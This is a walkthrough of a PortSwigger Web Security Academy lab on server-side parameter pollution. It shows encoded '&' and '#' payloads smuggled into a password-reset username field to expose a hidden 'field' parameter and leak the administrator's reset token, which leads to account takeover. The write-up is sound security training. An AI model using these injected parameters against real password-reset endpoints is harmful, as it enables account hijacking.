---
title: "Server-side Parameter Pollution in the Query String | PortSwigger"
description: >-
  Server-side Parameter Pollution in the Query String notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: plug
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Server-side Parameter Pollution in the Query String

### Exploiting Server-side Parameter Pollution in a Query String

{% embed URL="https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-the-query-string" %}

**Lab objective**/
Log in as administrator and then delete user **carlos**.

#### Functionality Forgot Password

A password reset feature is available.

<figure><img src="../../.gitbook/assets/{9B732EA6-DD9F-4789-BCAF-FCEC70EE0235}.png" alt=""><figcaption></figcaption></figure>

The request sent to the server is as follows:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator
```

The server response is:

```json
{
    "type":"email",
    "result":"*****@normal-user.net"
}
```

<figure><img src="../../.gitbook/assets/{A54A7CCD-2894-4089-AE15-958835C18396}.png" alt=""><figcaption></figcaption></figure>

#### Attempts to Pollution Parameters

Try to add a new parameter via `&`:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&test=test
```

or encoded:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26test=test
```

The server answers:

```json
{
    "error": "Parameter is not supported."
}
```

#### Using the `#` Character

With `#`, behavior changes:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator#test=test
```

or encoded:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%23test=test
```

Server response:

```json
{
    "error": "Field not specified."
}
```

This indicates the existence of a **field** parameter expected on the server side.

#### Discovery of the `field` Parameter

Send the following request:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&field=test
```

Then we combine `field` with `#` to inject additional values:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator&field=x#
```

or encoded:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26field=x%23
```

<figure><img src="../../.gitbook/assets/{AFCCC233-C3E2-4A82-AD56-82807CA60D76}.png" alt=""><figcaption></figcaption></figure>

By testing different **server-side variable names**, you get a valid answer with the code **200**, revealing the fields **email** and **username**.

<figure><img src="../../.gitbook/assets/{36C55901-E1A3-4812-8033-3D1F36570C6A}.png" alt=""><figcaption></figcaption></figure>

#### Analysis of JavaScript File forgot-password.js

An accessible JavaScript file reveals the following logic:

* The form data is manually encoded.
* The query is sent via `fetch` in POST.
* If the answer contains the `result` property, the message  Please check your email  is displayed.
* A **reset-token** parameter is recovered from the query string:

```javascript
let forgotPwdReady = (callback) => {
    if (document.readyState !== "loading") callback();
    else document.addEventListener("DOMContentLoaded", callback);
}

function urlencodeFormData(fd){
    let s = '';
    function encode(s){ return encodeURIComponent(s).replace(/%20/g,'+'); }
    for(let pair of fd.entries()){
        if(typeof pair[1]=='string'){
            s += (s?'&':'') + encode(pair[0])+'='+encode(pair[1]);
        }
    }
    return s;
}

const validateInputsAndCreateMsg = () => {
    try {
        const forgotPasswordError = document.getElementById("forgot-password-error");
        forgotPasswordError.textContent = "";
        const forgotPasswordForm = document.getElementById("forgot-password-form");
        const usernameInput = document.getElementsByName("username").item(0);
        if (usernameInput && !usernameInput.checkValidity()) {
            usernameInput.reportValidity();
            return;
        }
        const formData = new FormData(forgotPasswordForm);
        const config = {
            method: "POST",
            headers: {
                "Content-Type": "x-www-form-urlencoded",
            },
            body: urlencodeFormData(formData)
        };
        fetch(window.location.pathname, config)
            .then(response => response.json())
            .then(jsonResponse => {
                if (!jsonResponse.hasOwnProperty("result"))
                {
                    forgotPasswordError.textContent = "Invalid username";
                }
                else
                {
                    forgotPasswordError.textContent = `Please check your email: "${jsonResponse.result}"`;
                    forgotPasswordForm.className = "";
                    forgotPasswordForm.style.display = "none";
                }
            })
            .catch(err => {
                forgotPasswordError.textContent = "Invalid username";
            });
    } catch (error) {
        console.error("Unexpected Error:", error);
    }
}

const displayMsg = (e) => {
    e.preventDefault();
    validateInputsAndCreateMsg(e);
};

forgotPwdReady(() => {
    const queryString = window.location.search;
    const urlParams = new URLSearchParams(queryString);
    const resetToken = urlParams.get('reset-token');
    if (resetToken)
    {
        window.location.href = `/forgot-password?reset_token=${resetToken}`;
    }
    else
    {
        const forgotPasswordBtn = document.getElementById("forgot-password-btn");
        forgotPasswordBtn.addEventListener("click", displayMsg);
    }
});
```

This confirms the existence of a usable **reset/ token** parameter.

#### Operating the `reset_token` Parameter

This parameter is then injected via server pollution:

```bash
csrf=MTAvOmFchCqpCjEEyY6azPU4tdsDvpQl&username=administrator%26field=reset_token%23
```

The server answers:

```json
{
    "type":"reset_token","result":"62ptz5mdgs48omh0u3uf3z7b7w9kiybt"
}
```

<figure><img src="../../.gitbook/assets/{2143BA52-D807-4754-A6C9-5D412B0E791D}.png" alt=""><figcaption></figcaption></figure>

#### Reset Administrator Password

Using the token obtained, you access the following URL:

```bash
/forgot-password?reset_token=62ptz5mdgs48omh0u3uf3z7b7w9kiybt
```

This allows you to reset the administrator's password, log in with this account, and then delete the user **carlos**, thereby validating the lab.

<figure><img src="../../.gitbook/assets/{A489DFA8-7409-4871-B5B3-58243240F22D}.png" alt=""><figcaption></figcaption></figure>
